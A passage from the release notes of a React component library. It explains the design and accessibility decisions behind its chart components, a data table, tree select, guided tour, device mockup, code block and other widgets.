  No legend: the rows **are** the category axis and are already named down the side, so `legend` is `Omit`ted from the props rather than accepted and ignored. The pointer is measured to a mark's body rather than its centre, so anywhere along a bar counts — a span can be two hundred pixels whose centre a pointer never goes near. The arrow keys walk the spans, not the rows.

  Both ends of a span are rounded, which needed a new `BarEnd`: a bar grows from a baseline and has one data end worth softening, and a span has no baseline at all. The first attempt drew it as a left-rounded path unioned with a right-rounded one, which is a rectangle with four square corners.

  The frame gained the two things a chart whose marks are not a grid needs: a caller-supplied `scale`, and a caller-supplied `table`. A timeline's rows hold a variable number of spans, so a column per span would give the table as many columns as its busiest row; each row's cell writes its spans out instead.

- **`MPHeatmapChart`**, and a **sequential ramp** to colour it with. The eight chart slots are an identity channel — they say which series, and nobody can tell whether slot 6 is more than slot 3 — so a cell that has to say _how much_ needed a different kind of colour entirely.

  Five steps on slot one's hue, fitted the same way the categorical palette was and validated against the skill's ordinal checks: monotone lightness, adjacent steps at least 0.06 apart, one hue throughout, and the step nearest the page clearing 2:1 against it. Both schemes pass all four. That last check is what put the light end at 0.755 rather than somewhere paler, and the dark end at 0.405: the lowest cell of a heatmap has to be a reading rather than a hole.

  **The scheme flips the anchor, not the hue.** Pale to deep on a light page, deep to bright on a dark one, because "more" has to be further from the page in both — a ramp that ran the same way in the dark would put its high end where the eye reads nothing.

  Steps rather than a gradient, and the documentation says why: given a smooth fill a reader can say "darker" and nothing else, where five bands let them match a cell against the legend and come away with a number. The legend is therefore the ramp itself rather than a key.

  A `null` cell is an empty outline, not the lowest step. The bottom of a ramp is a reading, and painting "no data" as "the least" is the bridged line's mistake with the added problem that here it looks exactly like a real quiet hour. The cell under the pointer is ringed rather than recoloured, because a cell that changed colour on hover would be reporting a different number at the one moment it is being read.

  It also sidesteps the cap `MPScatterChart` ran into from the other side: every cell touches its neighbours, and colour separates only three touching things — but a ramp is not being asked to separate anything, only to be ordered.

- **`MPGaugeChart`**, one reading on a dial, with the trouble drawn on the face.

  **It is a meter in the markup**, not a picture with a label — `role="meter"` carrying the value, the minimum and the maximum, exactly as `MPMeter` does, because they are the same quantity in two shapes. That is also why it has no table behind it and no hover layer: a chart of one number has nothing a reader could uncover that the figure in the middle is not already saying.

  `thresholdColor` moved out of `MPMeter` into `internal/threshold.ts` so both read it. Two copies of a six-line scan would agree until the day one was edited alone, and where the amber starts is exactly the thing a dial and a bar on one page must not disagree about. Its own file rather than a section of `internal/chart.ts`, because a bar is not a chart and should not be handed the scales and the path builders for six lines.

  `bands` paints the thresholds onto the **track** as well as into the reading, which is the argument for this shape over a bar: "how close is this to trouble" gets answered by where the reading stops rather than by arithmetic. The documentation says so, and says plainly that a gauge without thresholds is a statistic with a decoration round it.

  How far the arc hangs below its centre is computed from the sweep rather than assumed, so a 240° dial does not float in its box and a 300° one is not clipped; past 300 the two ends meet and the reader cannot tell start from finish, so that is where `sweep` stops. Both ends carry a tick, because without them a full dial and a dial with no scale look the same.

- **`MPScatterChart`**, and the second value axis the frame did not have. Until now the category axis was either a row of columns or a set of evenly spaced ticks; `xScale="value"` makes it a scale of its own, so a point's `x` is a **position** rather than a column heading and two marks at the same index in two series are the unrelated observations they actually are.

  **Neither axis starts at zero.** A position claims nothing about proportion, so cropping both scales moves every mark by the same amount and the relationship survives; forced to zero, two measures living between 40 and 60 end up in one corner.

  **Three series is the cap on colour alone, so the marks take shapes too.** On a line or a bar only neighbours meet, and the palette's adjacent pairs were fitted for that. On a scatter any two marks can sit side by side, and eight slots are separable pairwise only to the third — a property of the colour space, not of this palette. The five shapes are each scaled to the same _area_, because a square inscribed like a circle carries a third more ink and a triangle half as much, and a series that looked heavier for no reason in the data would be the second lie fixing the first. The legend swatch is the shape rather than a dot.

  The grid runs both ways here and nowhere else: there is no column to be in, and reading a mark's x off the picture is half of what the reader came for. For the same reason there is no crosshair — it would be a line through one dot.

  Bubbles are sized by area rather than radius. Area goes as the square, so the naive version shows four times the ink for twice the number, and the smallest bubble is a floor rather than nothing because a mark of no radius is a point that has been deleted.

  There is no trend line and there will not be one. A fitted line is a claim about which model over what range with what confidence, and a component that drew one would be putting that claim in the reader's head with no way to check it.

  One frame fix came with it: a mark's hover panel is now titled with the mark's **own** x rather than with the label shared at its index. That was wrong for every chart that supplies marks, not only this one.

- **`MPPieChart`**, and the split that made it possible. A pie has no axes, no scales and no columns to hit-test, so reaching into the cartesian frame for a legend would have carried all three; the legend, the hover panel, the spoken readout, the table and the arrangement holding them now live in `internal/ChartChrome.tsx`, and the frame is one more consumer rather than the owner. The split stylesheet is cut along the import graph a file at a time, which is what makes that a size question and not a taste one.

  **It takes `data` and not `series`**, because that is what a pie is: the slices are the entities, so each takes a palette slot of its own and the legend lists them. That also makes the legend do more work here than anywhere else — a slice has no axis to be read against, so the swatch and the name are the whole identity channel.

  **A negative is left out.** It has no share of a whole, and both ways of forcing one in are wrong: as an absolute it claims the opposite of what it means, and as a signed sweep it runs backwards over the slice beside it. The table still has the number.

  A single-slice pie is drawn as **two** arcs. An SVG arc is defined by its endpoints, so a sweep of exactly 360° starts and ends at the same point and renders as nothing at all — a chart of one category would have come out blank.

  The gap between slices is a stroke in the page's own colour rather than a narrowed sweep, because a slice shortened to make room reports a smaller number than it has. Labels are **shares** rather than values, since a share is what a pie is a picture of, and one that will not fit its slice is dropped rather than clipped or spilled onto its neighbour.

  The documentation says when not to use it, at length. An angle is a poor thing to compare, two slices within a few percent of each other are indistinguishable, and past about six slices the answer is a bar chart.

- **`MPBarChart`**, grouped or stacked, upright or on its side. The third consumer of the frame, and the first to use the orientation the frame has carried since it was written.

  **Its axis starts at zero and there is no prop to stop it.** A bar's length is proportional to its value only from a zero baseline, and a cropped one makes a bar twice the height of its neighbour stand for a value five percent larger — in the shape a reader trusts most. `yAxis={{ min }}` still moves the scale, because a caller who says so has said so; it is simply the wrong tool, and the right one is a line chart, whose marks claim nothing about proportion.

  Rounded at the data end and square at the baseline, with **which end that is** coming from the sign and the orientation together: a negative bar hangs below the axis and a horizontal one grows sideways, and in both the corners to soften are the ones furthest from zero. An inner segment of a stack is rounded nowhere — both of its faces are boundaries between shares rather than the end of anything, which is now a fifth value of `barPath`'s `end` rather than a cast.

  Hiding a series widens the survivors instead of leaving a hole in every category, because the band is divided between the series that are actually drawn. Bars have a maximum thickness so that two categories in a wide chart are not two slabs half the plot across.

  `barPath` was rewritten to round any two corners rather than only the top or bottom pair, which is what the sideways case needed; the sparkline's one call site now names its end instead of passing a boolean.

- **`MPAreaChart`**, the first chart to arrive against the frame rather than beside it — and the proof that the frame fits something other than what it was written for. Its whole implementation is the two edges of a band and how they stack.

  **Its axis starts at zero and the line chart's does not**, which is the one place the two have to disagree. A filled area's _size_ encodes the quantity, so the fill is proportional to the value only from a zero baseline; a line encodes _position_ and claims nothing about proportion. Data that wants a cropped axis wants a line.

  **The two pixels between stacked bands come out of the band above the boundary.** Every band's top edge stays exactly where its cumulative total puts it, because that edge is the data — taking the gap from below would move a value to make room for a separator. Positives stack up and negatives stack down, so a category holding +8 and −3 is two runs from the baseline eleven units apart rather than one band that has crossed itself, and a `null` contributes nothing rather than resetting the running total.

  Only visible series are in the stack, so hiding one re-stacks the survivors instead of leaving a hole; the colours stay where they were, since a slot comes from a series' place in the array. Bands are faint where they overlap and nearly solid where they stack, which is the same rule stated twice: a fill is only as opaque as the thing behind it allows.

  `areaPath` is now `bandPath` with a flat second edge. A ribbon between two runs is the general shape, a gap in _either_ edge is a gap in the band, and both edges take the same curve — a smoothed top over a straight bottom disagrees with itself about where the band is between two points.

- **`MPLineChart`**, and the frame the other charts are going to arrive against: two axes, a value scale, a band scale, a grid, a legend, a crosshair, a hover panel and the table behind the picture. Written with one consumer, because a frame written for nobody is a frame that fits nobody.

  **The axis does not start at zero, and that is the one place this chart and the bar chart have to disagree.** A bar's _length_ means its value, so a bar chart cropped above zero lies about proportion. A line's _position_ means its value and nothing about the mark claims proportionality, so cropping moves every point by the same amount and the picture survives — while forcing zero onto a series that runs between 3,200 and 3,400 draws a flat line, which reports a real change as nothing happening. `yAxis={{ min: 0 }}` where zero genuinely is the baseline.

  The scale rounds **outward** to 1-2-5-10, so a maximum of 4,830 becomes 5,000 and the tallest mark stops short of the ceiling; a plot whose last point touches the frame reads as clipped even when it is exactly right. Where both ends are pinned the ends cannot move, so the _step_ gives instead, searched across a family widened by a half step until one divides the range exactly — on an axis pinned to 99.5 and 100, the alternative is leaving 100 off it.

  **The hit target is the whole column, not the line.** A two-pixel stroke is not something a pointer can be asked to land on. Everything the pointer does the keyboard does too: the plot is one tab stop, the arrows walk the columns, `Home` and `End` reach the ends, and `Escape` clears the reading. The live region announcing each column is a **sibling** of the plot rather than a child of it — `role="img"` is a leaf role, so everything inside it is cut out of the accessibility tree and a live region in there announces to nobody.

  Every chart renders its data as a table, clipped rather than drawn, and points `aria-describedby` at it. A reader who cannot see the plot gets the numbers themselves rather than a summary; a reader who can is not made to scroll past a table they did not ask for.

  Labels are cut to their slot rather than dropped — five categories called "Onboarding flow" would otherwise leave one label on the axis, and an axis with one label is not a shorter axis but an unlabelled one. Ticks are never cut, because half of `12.4K` is not a smaller number but a wrong one. Both axes keep their last label when it fits and drop it when it would overlap, which is measured rather than assumed: forcing it turns a missing "Jun" into "MayJun".

  Written values and legend names wear ordinary ink, never the series colour. A number in the mark's colour is one the reader decodes before they read it, and it fails outright in `forced-colors`. `markers="auto"` drops the dots once the line is denser than they are, keeping only the active column's — a crosshair with nothing on it leaves the reader to work out which line it crossed.

  The chart brings no surface of its own. It draws a figure, not a card, so a dashboard's panels stay the caller's decision.

  New in the message table: a `chart` namespace of three strings, filled in for the eighteen locales. New in `types.ts`: `MPChartSeries`, `MPChartPoint`, `MPChartDatum`, `MPChartCategory`, `MPChartAxis`, `MPChartLegend`, `MPChartTooltip` and the three unions beside them, which the remaining seven charts will take unchanged.

- **`MPSparkline`**, a series as a mark, in the space of a word. Three shapes, three curves, and nothing else: no axes, no legend, and nothing to read a value against. It answers which way this has been going.

  **It has no hover layer, and that is the deviation worth stating.** Every other chart here ships one, because a chart is a thing a reader interrogates — but this is thirty pixels tall, has no axis to read a value against, and a floating card over a mark that size covers the mark. What it has instead is a sentence: the accessible name gives the point count and the two **ends**, which is where the direction lives. "120 to 400" says which way it went; "90 to 410" does not.

  A `null` breaks the line rather than being joined across. A straight line through a value nobody has is the one kind of invented data a reader would never guess was invented, because it looks exactly like the rest of the line — and an area closed over the same gap paints the lie across more of the picture. A lone point between two gaps is drawn as a dot, having no line to be part of.

  `smooth` is a monotone fit, so a rising run never turns back on its way up and the lowest number in the data is the lowest point on screen; an ordinary spline overshoots both, and a chart that draws a dip has reported one. `step` turns halfway between two points, because turning at either end draws one of the two values as lasting longer than it did.

  The shape is drawn in a fixed viewBox and stretched to fit — eight points and a hundred fill the same width, since a mark that narrowed as its series grew would change meaning with its own length — with `non-scaling-stroke` keeping two pixels two pixels inside it. The end dot is a zero-length round-capped path rather than a `<circle>` for the same reason: a radius is in viewBox units, and in a stretched box it comes out an ellipse as wide as the element.

  New in the message table: a `sparkline` namespace of one string, filled in for the eighteen locales.

- **The chart palette**, and **`MPStatistic`**, which is the first of the ten chart components and the only one with no plot in it.

  **The palette was going to be derived from `--mp-source-color` and it is not, because the measurement said no.** Rotating eight hues off the seed is the obvious answer — it themes for free and it is one line per slot. Colour-vision deficiency collapses the red-green axis at _absolute_ hues, though, so a ramp whose adjacent pairs are clear of that axis puts a different pair straight onto it the moment the whole thing is rotated: fitted to the default seed and re-checked against five others, the rotated ramp failed the protan/deutan separation for four of the five. So the hues are fixed and only the lightness follows the scheme. Slot one is the default seed's own blue, which is why an untouched theme looks of a piece, and that is where the resemblance ends.

  The eight were fitted rather than chosen — hues at least 30° apart, chroma 0.15 browser-clamped per hue, and a lightness per slot per scheme, searched until all of it held in both schemes: lightness inside the readable band, chroma above the grey floor, every **adjacent** pair at ΔE 8 or better under protanopia and deuteranopia (the fit clears 16.2 light, 13.7 dark), every adjacent pair at ΔE 15 or better under ordinary vision (26.5 and 20.6), and 3:1 against the surface for all eight. `--mp-chart-3` overrides one, exactly as a colour role is overridden.

  **Three is the cap where any two marks can touch** — a scatter, a bubble chart, a heatmap. Eight slots are pairwise-separable only to the third, and no ordering of eight does better; that is a property of the colour space rather than of this palette.

  `MPStatistic` itself is the chart you draw when there is nothing to plot. A single number has no shape, no order and no second dimension, and putting one on a pair of axes is the most common way a dashboard wastes a panel.

  Four digits stay and five do not: `1,284` is taken in at a glance and `1.3K` threw two of them away to save two characters, while at `12,900` the digits have stopped being read and started being counted. A `format` turns compacting off on its own.

  **`betterWhen` is a prop and not an assumption.** Churn, latency, cost, error rate and open incidents are all better when they fall, and a component that painted every fall red would be wrong about four tiles in eight — wrong confidently, in the one colour a reader trusts without checking. Flat is a third state rather than a quiet rise, and a move from zero is written as an absolute, because something that was nothing has not grown by an amount and every percentage that could go there is one a reader would believe.

  The arrow is the second channel, so the tile still reads in grayscale and in `forced-colors`; it stays `aria-hidden` with no sentence behind it, because the number beside it already carries a sign. And the figure itself is `on-surface` in every state — only the move is coloured, since a reported value that changes colour with its own trend is one the reader has to decode before reading.

- **`MPTour`**, a guided walk over a page that already exists: a few steps, each anchored to something on screen, with the dimming cut away around it.

  **The dimming never takes the pointer, and that is the whole difference between a tour and a sequence of dialogs.** A reader can use the control being pointed at while the card is up, so everything they learn they learn by doing rather than by reading that it can be done. Nothing outside the card is blocked, no focus is trapped, and neither a press outside nor the focus leaving ends the tour — only Escape, the ×, and the card's own buttons. It does not blur the page either, where `MPOverlay` does: a 2px blur says "you cannot use this right now", and a tour is saying the opposite.

  The hole is **one element carrying a shadow larger than any screen**, not four rectangles around the target. Four rectangles never quite meet at the corners, and the seams show as hairlines across the page the moment the dimming is anything but opaque — which MD3's scrim, at 32%, is not.

  Steps are given by **selector** rather than by element or ref, because what a tour is about is already on the page: a step can point at something another part of the application renders, or at a route that had not loaded when the tour was written. A step with no target is centred over the page with nothing cut out, which is what a welcome step and a closing step are.

  **Nothing in the platform reports that an element has moved.** A `ResizeObserver` fires when it changes size; `scroll` and `resize` fire when the window does. A banner loading above the target moves it and says nothing, and the hole is left beside the thing it was pointing at. So the tour reads the target's position every frame while it runs, which is the answer a positioning library gives to the same question — with the rect compared before any state is set, so a page holding still costs a read and nothing else. It is bounded by what makes it acceptable: a tour is up for seconds, one at a time, over a page the reader is looking at rather than working in.

  `onFinish` fires on the last step's button and nowhere else. Skip, Escape and the × all close the tour without it, which is what keeps an onboarding flow that writes "seen" on finish from marking itself complete for somebody who left.

  New in the message table: a `tour` namespace of five strings — the four buttons and the counter — filled in for the eighteen locales. The × is `common`'s, because it is the same × every sheet in the library closes with.

- **`MPDataTable`**, a grid of data with the four things a reader does to one: put it in order, cut it down, step through it and take some of it away — plus a file to keep. Sorting, a search, pages, resizable columns, row selection and a CSV download.

  **It is a separate component from `MPTable` rather than a mode of it.** `MPTable` is the presentational half and should stay that way: a page that only shows a grid has no business shipping a comparator, a CSV writer and a page clamp to do it. What the two share is the geometry — `internal/table.ts` now holds the cells' room, the type they are set in and the slot a row's background is read from — so a data table never sits a pixel off the plain table beside it in the same form. The arithmetic went to `internal/data-table.ts` for the reason `internal/mockup.tsx` gives: a component whose interesting fifty lines are buried in machinery is a component nobody can read.

  The rows are **searched, then filtered, then sorted, then paged**, which is the only order in which each step means what it says. Sorting before searching orders rows nobody will see; paging before either cuts a page out of a list the reader has not asked for yet.

  Three sort states per column rather than two, because the order the rows arrived in is a state nobody can get back to by pressing anything if the cycle has only two. The direction is handed to the comparison rather than applied to what it returns, and that is load-bearing: **an empty cell sorts last whichever way the column runs**, and a sort that reversed the result would have reversed the empties with it. A run of digits inside a string reads as a number, so `item2` comes before `item10`.

  A row's searchable values are folded **once** and joined into one string, on a character no keyboard produces — so a query cannot span the seam between two cells and find a row on text that is not next to itself. The alternative is a `toLocaleLowerCase` on every cell of every row on every keystroke, which is the shape of API a `matches(row, query)` signature quietly asks for.

  **`resizable` changes how the columns are laid out, and it has to.** Without it the browser balances the columns against their contents, which is what makes a plain table read well; a balanced column springs back from a drag, because a width in that layout is a hint rather than a measurement. The handle is a control rather than a target — it takes focus, the arrow keys move it, and Home puts the column back — because column width is a real preference and there is no other way to get it.

  A row that answers a press has to answer a keyboard, and two hundred rows that each did would be two hundred tab stops. So there is exactly one route into a row and `checkboxes` picks it: with ticks, the tick is the control; without them, the row is.

  The download writes **every row the reader is looking at, not the page they are on** — the search and the sort applied, the paging not, because a file of page three is not a file anybody asked for. RFC 4180 escaping, and a byte-order mark in front: Excel reads a UTF-8 CSV without one as the local code page, so every non-ASCII name in it arrives as mojibake.

  What it deliberately does not do: virtual scrolling, cell editing, grouped rows with aggregates, column reordering, frozen columns, and a server-side mode. Each is a component's worth of decisions rather than a prop, and a table that half-did six of them would be worse than one that does five things completely.

  New in the message table: a `dataTable` namespace of seven strings, filled in for the eighteen locales. Its two counts read as labels — "Rows: 7" — in every language that inflects a noun for number, because `{total} rows` says "1 rows" one time in seven and the alternative is a plural form per language in a table that holds one string per key.

- **`MPTreeSelect`**, a value chosen from a tree rather than from a list — the gap between `MPSelect`, which is a flat list behind a field, and `MPTreeView`, which is a hierarchy with no field. A category, a folder, an org-chart node and a region all live somewhere, and a flat list flattens the somewhere away.

  **Branches are not answers by default.** The branches are the taxonomy and the leaves are the answers, and a "Europe" that can be chosen alongside "France" is usually a data model nobody meant; `selectableBranches` is how the day it _was_ meant gets said, and an item's own `selectable` overrules the rule either way.

  A branch that cannot be chosen is deliberately **not a disabled row**. It looks like every other row, takes focus, and opens and shuts — a taxonomy whose branches do not open is a list with extra steps, which is what a tree was chosen over. Its press is answered before the tree sees it rather than filtered out of what the tree reports, because the tree reports a press in single-value mode as the whole new selection: filtered, `['europe']` would arrive as an empty one and a press on a heading would clear the field and shut the popup on the way past.

  **A search keeps the ancestors of a match.** Filtered to bare matches a tree is a list, and "Seoul" under nothing at all does not say which Seoul. Two rules follow from the same reasoning: a node that matches keeps _all_ of its children, because having found the branch the reader asked for, hiding what is inside it is the opposite of helpful; and every branch the filter kept is opened, because a match folded inside a shut parent is a match the reader was not shown. The field's placeholder is the "Search" `MPTransfer` already writes down — the same field doing the same job — rather than a nineteenth translation of the same word.

  It is built on the shell the four date and time pickers wear, so the trigger is an `MPTextField`'s notched outline to the pixel — and it is the first of them with no glyph of its own, which is what turned up the label bug below.

- **`MPTreeView`** and **`MPTreeItem`**, a tree of rows that open and shut. There is no Base UI primitive under it — the library has no tree — so the three things the pattern owes are most of the component: the `tree`/`treeitem`/`group` roles, one tab stop for the whole widget, and the arrow keys that walk it.

  The keyboard is handled once, at the top, because a tree's arrow keys are questions about the _tree_ — what is the next visible row, where is my parent — and the only element that can answer them is the one holding all of them. Right and Left swap under RTL, read off the element rather than off a prop: a caller may have set `dir` three ancestors up.

  The disclosure arrow is a span rather than a button, and that follows from the ARIA pattern: the `<li>` is the `treeitem` and it is what takes focus, so a button inside it would be a second tab stop in a widget that is supposed to have exactly one. What the arrow does is the interesting part — it opens the branch **without** choosing the row, which is the difference between pointing at a folder and opening one.

  A shut branch is unmounted rather than hidden, which is what keeps the order the arrow keys walk the same as the document order. A branch that is _shutting_ is a third state: it has to stay in the document while it collapses, and for that moment its rows are deliberately not part of the tree — pressing Down on a folder you just closed goes to the row after it rather than back into it.

  The row height is the one place in the library where a row leaves the control ladder. A field is 56dp at `md` because MD3 draws one at 56dp; a tree row is one line in a column of dozens, and six of those at 56 is a sidebar that shows six things. The trade — `md` at 40 is under the 48dp touch target, so a thumb wants `lg` — is stated rather than hidden.

- **`MPMockup`**, a picture of a device with a real page inside it. Three devices, six systems, four bezels, three finishes and four camera cut-outs, and the point of all of it is the screen: `children` are laid out against the machine's own resolution — 390 by 844 for a phone at `md` — and the whole device is then scaled once to whatever room it was given. A layout inside wraps where it would wrap on the machine rather than where it would wrap in the box the picture fits in.

  **That scale is a `transform`, and it is the one place in this library that uses one.** The rule it is an exception to is about controls: a scaled button is a button whose text was resampled at the moment it was pressed. Nothing here is pressed, and the scale changes only when the room does. What is _not_ an exception is the media query — `@media (max-width: 600px)` inside a phone mockup on a laptop is false and always will be, because nothing on a page can change what the window is. Content that has to respond inside the frame wants a container query, which the documentation says.

  `size` sets neither a height nor a type scale here, as on `MPBox`. It picks between five **real** resolutions per device, because the number that matters is the one a media query fires at: a layout checked at 390 and 430 has been checked at the two widths most phones actually are.

  Hardware is a photograph and software is a page. The finishes are fixed colours and do not follow the theme — a graphite phone stays graphite on a page switched to dark — while the chrome on the screen is drawn from `surface` and `on-surface`, so the frame stays a frame around your page rather than a picture of somebody else's screenshot. The exception inside the exception is macOS's three window lights, which are a shape rather than a surface.

  Every system bar takes its own room rather than covering the content, so `systemUi={false}` gives the screen back to `children` rather than uncovering anything. The cut-out is the other way round: it is hardware, drawn whether or not the chrome is, because a phone does not stop having a camera because the status bar was turned off.

- **`MPFloatingBottomNavigation`**, the same row of destinations as `MPBottomNavigation`, lifted clear of the bottom edge so the content keeps going underneath. The same `<nav>`, the same `MPBottomNavigationItem` children, the same `aria-current="page"` and the same refusal of `role="tablist"`.

  Everything about the shape follows from `offset`. Because the page runs below it the sheet is a stadium rather than a bar with two corners; it is only as wide as its destinations, so those are as wide as their own contents rather than a share of the screen; it carries a shadow by default, because a lozenge lying flat over what it floats above reads as a mistake; and it names only the destination the reader is on, since five drawn names would stretch it back into a bar.

  **There is no second highlight.** A floating bar could have one tile that slides between destinations; this deliberately keeps the pill each item already wears, because the specification draws one selected treatment and a lozenge with both would say where the reader is twice, on two different curves.

  `safeArea` moves the whole sheet here rather than the row inside it, which is what the full-width bar has to do: there is nothing under a floating bar that has to stay covered.

- **The bottom navigation context moved to `internal/bottom-navigation.ts`**, so an `MPBottomNavigationItem` works in either bar without knowing which it is in. The import would otherwise have run the wrong way — a floating bar reaching into the full-width bar for a context would carry its height table and position map into every page that rendered either.

- **`MPHoverCard`**, a card that opens when the pointer rests on something and holds a preview of what is on the other side of it. It fills the gap between the two popups already here: a tooltip is a label the pointer never reaches, a popover is a panel that was asked for by a press, and this one is uninvited like the first and reachable like the second — the pointer can cross into it, and a link inside it can be followed.

  Because it is uninvited it is never the only way to anything. A keyboard with no hover, a touchscreen with no pointer and a screen reader all arrive by the trigger's own route, so whatever is in the card has to exist on the page the trigger leads to as well. There is deliberately no keyboard equivalent bolted on: a card that opened on focus would interrupt every keyboard reader tabbing through a paragraph of links.

  `title` and `description` are wired to `aria-labelledby` and `aria-describedby` by hand, because Base UI's preview card has no `Title` or `Description` part the way its popover does — without them the card is a sheet a screen reader reads cold.

  No `variant`, no `color` and no `elevation`, for the reasons `MPPopover` gives.

- **`MPToolbar`**, a bar of controls: an application header, a page's action row, the strip along the bottom of an editor. `start` and `end` are pinned to their ends and `children` takes what is left — the arrangement every toolbar has ever had, laid out here rather than left to a caller and the spacer `<div>` they have to remember. The middle stays `flex-1` even when empty, or a bar with only a logo and a button collapses the two together in the centre.

  It takes no height. A toolbar is as tall as the controls in it plus its padding, and that padding is the `size`/`density` pair every other surface uses, so the dense bar is `density={-2}` rather than a second prop meaning the same thing.

  **It has no `role="toolbar"`, deliberately.** That role is a promise about keyboard behaviour — one tab stop for the bar, arrow keys between the controls in it — and a bar that claims it without implementing it is worse for a keyboard reader than one that claimed nothing. A page header wants `render={<header />}`, which is a landmark and is true; a genuine roving-focus toolbar wants `MPButtonGroup`, which is one.

  `elevation` is unset by default, so the bar is flat even when it is pinned: a shadow under a header says "there is content beneath this", which is only true once the page has been scrolled. A pinned bar also drops its corners, because a rounded corner against the edge of the screen is a gap with nothing behind it.

- **`MPCodeBlock`**, a viewer for one line of code or a thousand. Coloured, numbered, marked, copied, wrapped, scrolled — each off one prop, because the same component has to be a snippet inside a sentence and the full transcript at the top of a README, and those are one block with different things turned on rather than two components.

  **This adds `highlight.js` as the package's second runtime dependency** (BSD-3-Clause), and it is the only one that is _loaded_ rather than imported. Every grammar sits behind an `import()`: a block with `highlight={false}` fetches nothing at all, a block that colours TypeScript fetches the core and TypeScript and not the other thirty-three, and a page with no code block downloads none of it. `registerMPLanguage` is how a thirty-fifth language arrives, on the same arrangement `registerMPMessages` makes for the eighteen locales.

  It is drawn as lines even with no numbers and no prompt, because a line is what carries a number, a prompt and a place in the scroll. The numbers and the prompt are generated content, so they cannot be selected, cannot be found by find-in-page, and are not what the copy button puts on the clipboard: a transcript stays a transcript and still pastes into a shell.

  The block does not take the page's accent, and that is a decision. Code is read against a ground chosen for code, and the twelve hues that keep a keyword apart from a string apart from a number are not the four families MD3 has. Four themes ship — `auto` (the default, following the page's scheme the way every other surface here does), `dark`, `light` and `mono` — and `theme` takes any string, so a set of `--mp-code-*` properties under a `[data-mp-code-theme]` selector in your own CSS is a theme. **No third-party palettes are ported**: One Dark, Dracula, Nord and the rest are other projects' published work under their own licences.

- **`npm run measure` reports what is deferred**, because one component now defers part of itself. Each scenario is bundled twice — the second time with `highlight.js` external — and the columns report the smaller figure, which is what a page loads before it has drawn anything; the difference is printed beside it rather than dropped. `splitting: true` was the obvious way to measure the same thing and is the wrong one: esbuild emits a chunk for every `import()` it parsed, before tree shaking has decided the module is unreachable, so an `import { MPButton }` came out carrying thirty-six grammar chunks that no real build emits.

- **`MPDataList`** and **`MPDataListItem`**, a list of things and what they are called: a details panel, the summary of a record, the metadata under a heading.

  Not a two-column `MPTable`, and the difference is the whole reason it exists. A table is a grid of rows all of the same shape, and a screen reader walks it as one — announcing column headers, offering cell-by-cell navigation, counting rows. That is right for a set of records and wrong for one record's fields, where the column headers would be _Field_ and _Value_ and neither says anything. This is a set of pairs, each announced as "label, value", which is what a details panel actually is. So it is a real `<dl>` of real `<dt>`/`<dd>` pairs.

  `MPDataListItem` renders a fragment rather than a wrapper, because the two elements have to be direct children of the `<dl>` for the grid to line every label up against every other. It carries no `size` or `density` of its own either — those belong to the list.

  `dividers` behaves differently in the two orientations, and has to. A horizontal pair shares a grid row, so the hairline goes on both halves to reach across; a vertical pair is two rows, and a line on the `<dd>` would divide a label from its own value — the one place in the list with nothing to divide.

  The gaps are custom properties rather than the literal class tables the rest of the library keeps, and this is the one component where that is the smaller answer: both gaps are read in four places across five rungs and four density steps, which written out is sixty strings for two numbers that then have to agree with each other by hand. It also makes the density step exact — 4dp off the gap, because a row here has no height of its own and the gap is the whole of what there is to take.

- **`MPAppLogo`**, a product's mark at a known size that is never an empty box. Four things can be it and exactly one is at a time: markup handed to `children`, an image at `src`, the initials of `name` on a tile, or — with no tile to put them on — the name itself set as the logotype. That last one is the point: `<MPAppLogo name="Voltage" />` is a logo for a product that has not drawn one yet, and swapping it for the real file later is one prop.

  What it adds over an `<img>` is the framing, which is the decision an image tag cannot make: a mark drawn as a bare glyph and a mark drawn with its own background need opposite treatment, and which of the two a file is cannot be worked out from the file. `bare` keeps the artwork's own proportions and draws nothing behind it — the default, because a logo file very often has the product's name set into it — while `app` and `circle` inset it into a tile of the page's own colour.

  The inset is a share of the **artwork** rather than padding on the tile, and that is not a stylistic preference: a percentage padding resolves against the containing block, which here is the whole lockup, so the same icon would be inset further the longer the product's name beside it got.

  The name lands in the document exactly once, and which element carries it depends on what the mark turned out to be — a logotype is the name, an image carries it as `alt`, and a glyph or a pair of initials get a clipped copy. `showName` turns the mark into decoration rather than a second reading of the same thing.

  No tagline, no version, and no `elevation`: that prop moves tone as well as shadow everywhere else it appears, and a logo tile's tone is the accent, so there is nothing for it to move to.

- **`initialsOf` moved to `internal/initials.ts`**, out of `MPAvatar`. `MPAppLogo` derives a product's initials the way the avatar derives a person's, and two copies of that rule is how a page carrying both ends up disagreeing with itself about what a two-word name comes to.

- **`MPMeter`**, how much of something there is on a scale known in advance — disk used, seats taken, quota spent, a password's strength. It looks like `MPProgressLinear` and means something else.

  A progress bar is about time: something is happening, this is how far it has got, it may have no value at all, and it is expected to move on its own. A meter is about quantity: the number is already known, it does not move unless the thing it measures does, and it is meaningful to say the reading is bad. A disk that is 94% full is not 94% finished, and the two carry different ARIA roles for exactly that reason — so `value` is required here and optional there.

  `thresholds` is where the bar changes colour, and it names **roles** rather than colours. MD3 has four accent families and none of them is `warning`, so an amber band is `tertiary` under whatever source colour the page is themed from; a threshold that named a colour would be a colour that ignores the theme, on the one component whose whole point is to be read at a glance. `from` is a value on the meter's own scale rather than a percentage, and the list is read in the order it was given rather than sorted, so a call site that listed the bands the wrong way round shows it.

  A new `MPThreshold` in the shared vocabulary rather than a type inside the component, because more than one shape reports the same reading: a meter and a gauge must not disagree about where the amber starts.

- **`MPAnchor`**, the headings of the page being read with the one the reader is in marked. A `<nav>` of real fragment links, so the rows jump to their headings with JavaScript turned off and are in the link list a screen reader can pull up; watching the scroll is added on top rather than being what holds it up.

  The marked row carries `aria-current="location"` rather than `"true"`. That value means "where the reader is within a set of links", which is what a table of contents reports; `"true"` is the current page, which is what a navigation menu's own entry says.

  `items` is given rather than scraped. Whatever produced the page knows its own headings and the ids on them, and a component that went looking for `<h2>`s would be guessing at which of them were content and which were chrome.

  Two things make the wrong row light up, and both have a prop: a sticky header (`offset`) and a scroller that is not the document (`container`). The rule is the last heading whose top has passed the line — the only one that reads correctly while scrolling up as well as down — with two deliberate consequences. Nothing is marked at the top of a page, because the reader has not reached the first heading. And the last heading is marked at the bottom whatever the measurement says, because its section usually has less under it than a viewport and its top never reaches the line at all.

  The rail's lit segment is a border on the row, never a marker that travels between rows: a thing moving under a reader who is already moving is the one animation a table of contents should not have.

- **`MPScrollZone`**, a strip of anything laid out in one direction and scrolled in it. Cards, chips, avatars or thumbnails run across the box or down it, in as many lines as you ask for, with a pair of buttons for the pointer that has neither a wheel nor a finger.

